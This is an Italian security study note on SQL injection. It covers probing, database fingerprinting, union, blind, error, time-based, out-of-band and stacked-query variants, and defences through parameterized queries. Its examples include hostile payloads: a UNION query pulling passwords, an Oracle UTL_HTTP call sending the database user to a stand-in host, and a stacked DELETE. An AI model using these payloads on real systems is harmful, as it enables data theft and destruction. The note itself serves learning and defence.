---
tags: [theory, cybersec, web-appsec]
aliases: [SQLi, Blind SQLi, Union-Based SQLi, Stacked Queries, OAST]
standards: [ISO/IEC 9075, OWASP]
ports_protocols: [HTTP/80, HTTPS/443]
date: 2026-12-13
---

# 🧠 SQL Injection (SQLi)

## 📖 Definizione e Principio di Funzionamento

La **SQL Injection (SQLi)** si verifica quando input non sanificati (form, query string, campi nascosti, header HTTP, cookie) vengono concatenati direttamente nelle query SQL di backend, permettendo all'attaccante di leggere, modificare o eliminare dati arbitrari.

## ⚙️ Anatomia Tecnica e Meccanismo

### Probing e Database Fingerprinting
- **Caratteri di controllo:** Apice singolo (`'`), punto e virgola (`;`), commenti (`--`, `/* */`, `#`), operatori logici (`AND`, `OR`), inversione dei tipi di dato.
- **Fingerprinting tramite errori:** MySQL (`Error 1064`), MSSQL (`80040e14 Unclosed quotation mark`), Oracle (`ORA-00933`), PostgreSQL (`PSQLException`).
- **Fingerprinting cieco (concatenazione):** MySQL (`'a' + 'b'`), SQL Server (`'a' 'b'`), Oracle/PostgreSQL (`'a'||'b'`).

## ⚔️ Vettori di Attacco e Varianti

1. **Union-Based SQLi:** Usa `UNION` / `UNION ALL` per estrarre colonne da altre tabelle (es. `' UNION SELECT 1,user_name,password,'1','1','1',1 FROM user_system_data --`).
2. **Boolean-Based Blind SQLi:** Deduce i dati bit a bit osservando risposte diverse per condizioni Vere (`AND 1=1`) o False (`AND 1=2`).
3. **Error-Based SQLi:** Forza eccezioni SQL per estrarre dati direttamente nei messaggi d'errore riflessi.
4. **Time-Based Blind SQLi:** Introduce ritardi condizionali (es. MySQL `AND IF(version() like '8%', sleep(10), 'false')--`).
5. **Out-of-Band SQLi (OAST):** Forza il DBMS a connessioni esterne verso un listener (`[[nc]]`), es. Oracle `UTL_HTTP.request('malicious.example.org')||(SELECT user FROM DUAL)--`.
6. **Stacked Queries & Stored Procedures:** Concatenazione di query (`1; DELETE FROM customers`) o iniezione in stored procedure non parametrizzate (`omar' or 1=1--`).

## 💥 Impatto e Exploit Chaining

- **Impatto diretto:** Esfiltrazione completa del database, bypass autenticazione, modifica/cancellazione dati.

## 🛡️ Hardening, Mitigazione e Rilevamento

- **Query Immutabili (risolutivo):** Usare **query parametrizzate** (es. Java `PreparedStatement` con `?`), query statiche o stored procedure prive di SQL dinamico interno.
- **Librerie:** Adottare **OWASP ESAPI** e seguire l'[OWASP SQL Injection Prevention Cheat Sheet](https://www.owasp.org/index.php/SQL_Injection_Prevention_Cheat_Sheet).

## 🔗 Collegamenti

- **Strumenti e Comandi:** [[sqlmap]] · [[nc]] · [[burp-suite]] · [[owasp-zap]]
- **Concetti correlati:** [[protocollo-http-e-gestione-sessioni]] · [[business-logic-error-handling-e-race-conditions]]
- **Playbook:** N/D
